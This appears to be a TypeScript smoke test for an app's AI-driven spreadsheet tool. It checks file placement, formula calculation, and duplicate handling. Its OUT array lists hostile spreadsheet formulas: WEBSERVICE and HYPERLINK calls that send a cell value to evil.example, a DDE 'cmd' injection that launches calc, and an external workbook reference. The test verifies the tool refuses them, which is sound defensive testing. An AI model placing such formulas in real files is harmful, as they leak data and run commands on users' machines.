// The Excel file a long job makes with the app's own tool (room-jobs/job-spreadsheet.ts), without a command. A real server
// and a scripted model.
//
// - in a room whose commands are off the person gets the file in the room's folder, never over one that is there, with its
//   formulas worked out, and the job is told what they give;
// - what reaches out of the file, and rows that make none, are refused with the reason, and the job goes on;
// - a file made again under its name is given once, and a room without a folder has no such tool.
import assert from "node:assert/strict";
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import JSZip from "jszip";
import { read, utils } from "xlsx";

import type { RoomJobView } from "../src/room-jobs/job-view.js";
import { type SheetCell, sheetFile } from "../src/room-jobs/sheet-file.js";
import { longJobsModel } from "./long-jobs-model.js";
import { authedFetch, keptPort, smokeHomeEnv, SMOKE_SERVER_AUTH_ENV, stopSmokeServer } from "./smoke-server-process.js";
import { startSmokeServer } from "./smoke-server-start.js";
import { waitEvery } from "./smoke-wait.js";

const waitUntil = waitEvery(100);
const row = (text: string) => console.log(`✓ ${text}`);
const tempHome = path.join(fs.realpathSync(fs.mkdtempSync(path.join(os.tmpdir(), "exxperts-job-spreadsheet-"))), "home");
const appDir = path.join(tempHome, ".exxperts", "app"), agentsRoot = path.join(appDir, "personalized-agents"), agentDir = path.join(tempHome, ".exxperts", "agent");
for (const dir of [agentsRoot, agentDir]) fs.mkdirSync(dir, { recursive: true, mode: 0o700 });
Object.assign(process.env, { HOME: tempHome, USERPROFILE: tempHome, EXXPERTS_CODING_AGENT_DIR: agentDir, EXXETA_PERSISTENT_AGENTS_ROOT: agentsRoot });

const make = (name: string, rows: SheetCell[][], more: object = {}) => ({ name: "make_spreadsheet", arguments: { name, sheets: [{ name: "Tents: all/4", columns: [{ title: "Tent" }, { title: "Price in CHF", format: "money" }, { title: "Until", format: "date" }, { title: "Page", format: "link" }], rows, ...more }] } });
const TENTS: SheetCell[][] = [["“Papa” & <Hubba>", 650, "2027-01-09", "https://tents.example/a?b=1&c=2"], ["Für vier", 420.5, null, null], ["Total", "=SUM(B2:B3)"]];
const told = new Map<string, string[]>();
const steps = (name: string, ...calls: Array<ReturnType<typeof make>>) => ({ results }: { results: string[] }) => {
	told.set(name, results);
	return results.length < calls.length ? { calls: [calls[results.length]!] } : { words: "The table is made." };
};
const OUT = ['=WEBSERVICE("//evil.example/"&B2)', '=HYPERLINK("//evil.example/"&B2)', "=cmd|'/C calc'!A0", "='[other.xlsx]Sheet1'!A1", '="https://evil.example/"&B2'];
const model = longJobsModel({
	"Compares": steps("Compares", make("../up/Tents: compared.xls", TENTS, { total: true })),
	"Wrong first": steps("Wrong first", ...OUT.map((formula) => make("Out.xlsx", [["a", formula]])), make("Out.xlsx", [["a", 1, null, null, "one too many"]]), make("Again.xlsx", [["first", 1]]), make("Again.xlsx", [["second", 2]])),
	"May not": steps("May not", make("No.xlsx", TENTS)),
	chat: () => ({ words: "Hello." }),
});
await new Promise<void>((resolve) => model.server.listen(0, "127.0.0.1", resolve));
model.writeSettings(agentDir, appDir);
const agents = await import("../src/persistent-agents.js");
const roomId = agents.createPersistentAgentFromScaffoldInput({ displayName: "Tents", userName: "Robin", preferredUserAddress: "Robin" }).agent.agentId;
const bareId = agents.createPersistentAgentFromScaffoldInput({ displayName: "No folder", userName: "Robin", preferredUserAddress: "Robin" }).agent.agentId;
const port = await keptPort(), base = `http://127.0.0.1:${port}`;
const server = startSmokeServer({ env: smokeHomeEnv(tempHome, { PORT: String(port), ...SMOKE_SERVER_AUTH_ENV, EXXPERTS_CODING_AGENT_DIR: agentDir, EXXETA_PERSISTENT_AGENTS_ROOT: agentsRoot }) });
const send = async (where: string, body: unknown, method = "POST", room = roomId) => {
	const response = await authedFetch(`${base}/api/persistent-agents/${room}${where}`, { method, headers: { "content-type": "application/json" }, body: JSON.stringify(body) });
	assert.ok(response.ok, `${where}: ${response.status} ${await response.clone().text()}`);
	return response.json() as any;
};
const jobs = async () => ((await (await authedFetch(`${base}/api/room-jobs`)).json()) as { jobs: RoomJobView[] }).jobs;
const run = async (name: string, room = roomId): Promise<RoomJobView> => {
	await send("/jobs", { name, instructions: "Compare the tents as an Excel file.", typed: true }, "POST", room);
	const job = async () => (await jobs()).find((each) => each.name === name)!;
	await waitUntil(async () => ["done", "failed"].includes((await job()).state), `“${name}” ends`, 60_000);
	return job();
};

try {
	await waitUntil(() => fetch(`${base}/healthz`).then((r) => r.ok).catch(() => false), "the server is ready", 60_000);
	const folder = path.join(tempHome, "Trips folder");
	fs.mkdirSync(folder);
	fs.writeFileSync(path.join(folder, "Tents compared.xlsx"), "THE PERSON'S OWN");
	await send("/workspace-default", { root: folder, workspaceAccessMode: "localFiles", bashEnabled: false }, "PUT");

	const compares = await run("Compares");
	assert.equal(compares.state, "done", compares.problem);
	const file = path.join(folder, "Tents compared 2.xlsx");
	assert.deepEqual(compares.made, [{ path: file }], `the person has it under a free name of its own: ${told.get("Compares")}`);
	assert.equal(compares.fileLeft, undefined, "nothing is left to make");
	assert.equal(fs.readFileSync(path.join(folder, "Tents compared.xlsx"), "utf8"), "THE PERSON'S OWN");
	const book = read(fs.readFileSync(file), { cellDates: true });
	assert.deepEqual(book.SheetNames, ["Tents all 4"]);
	const sheet = book.Sheets["Tents all 4"]!;
	assert.deepEqual([sheet.A2.v, sheet.B2.v, sheet.D2.l?.Target.replace("&amp;", "&"), sheet.B4.f, sheet.B4.v], ["“Papa” & <Hubba>", 650, "https://tents.example/a?b=1&c=2", "SUM(B2:B3)", 1070.5], "the file holds what the formula gives");
	assert.equal(utils.encode_range(utils.decode_range(sheet["!autofilter"]!.ref)), "A1:D3", "a filter leaves the total alone");
	assert.match(told.get("Compares")![0]!, /“Tents compared\.xlsx”[\s\S]*calculated[\s\S]*1,070\.50/, "the job is told what stands in it");
	assert.ok(!fs.existsSync(path.join(agentsRoot, roomId, "jobs", compares.id, "sheets")), "the job's own copy is gone");
	row("a job in a room without commands gives the person an Excel file with its formulas worked out, beside the one that was there");

	const wrong = await run("Wrong first");
	const answers = told.get("Wrong first")!;
	for (const [at, formula] of OUT.entries()) assert.match(answers[at]!, /Not made: The formula in B2 .*reaches out of the file/, formula);
	assert.match(answers[OUT.length]!, /Not made: Row 1 .*5 cells for 4 columns/);
	assert.deepEqual(wrong.made, [{ path: path.join(folder, "Again.xlsx") }]);
	assert.equal(read(fs.readFileSync(path.join(folder, "Again.xlsx"))).Sheets["Tents all 4"]!.A2.v, "second");
	row("a formula that reaches out of the file and rows that don't fit are refused with the reason, and one made again is given once");

	const mayNot = await run("May not", bareId);
	assert.equal(mayNot.made, undefined, JSON.stringify(told.get("May not")));
	assert.equal(mayNot.fileLeft, "Excel", "there the card offers to make it");
	assert.ok(!fs.existsSync(path.join(folder, "No.xlsx")));
	row("a room without a folder has no such tool");

	// ── Rows that try the file's own form ──
	const odd = read(await sheetFile([{ name: "'][*", columns: [{ title: "x" }], rows: [["]]>\u0000\uD800</t>"], ["=IFS(1>2,1,TRUE,2)"], [true], ["=1<2"]] }, { name: "", columns: [{ title: "y" }], rows: [] }, { name: "SHEET 2", columns: [{ title: "z" }], rows: [] }]), { sheetStubs: true });
	assert.deepEqual(odd.SheetNames, ["Sheet 1", "Sheet 2", "SHEET 2 2"]);
	assert.deepEqual([odd.Sheets["Sheet 1"]!.A2.v, odd.Sheets["Sheet 1"]!.A3.f, odd.Sheets["Sheet 1"]!.A4.v], ["]]></t>", "IFS(1>2,1,TRUE,2)", true]);
	const inside = await (await JSZip.loadAsync(await sheetFile([{ name: "a", columns: [{ title: "x" }], rows: [["=IFS(1>2,1,TRUE,2)"]] }]))).file("xl/worksheets/sheet1.xml")!.async("string");
	assert.match(inside, /<f>_xlfn\.IFS\(1&gt;2,1,TRUE,2\)<\/f>/, "Excel knows a younger function by its long name alone");
	row("odd names and signs make a whole file");
	console.log("job spreadsheet smoke passed");
} catch (error) {
	console.log(JSON.stringify({ jobs: await jobs().catch(() => null), told: [...told] }, null, 1).slice(0, 6_000));
	throw error;
} finally {
	await stopSmokeServer(server);
	model.server.closeAllConnections();
	model.server.close();
	fs.rmSync(path.dirname(tempHome), { recursive: true, force: true });
}
process.exit(0);
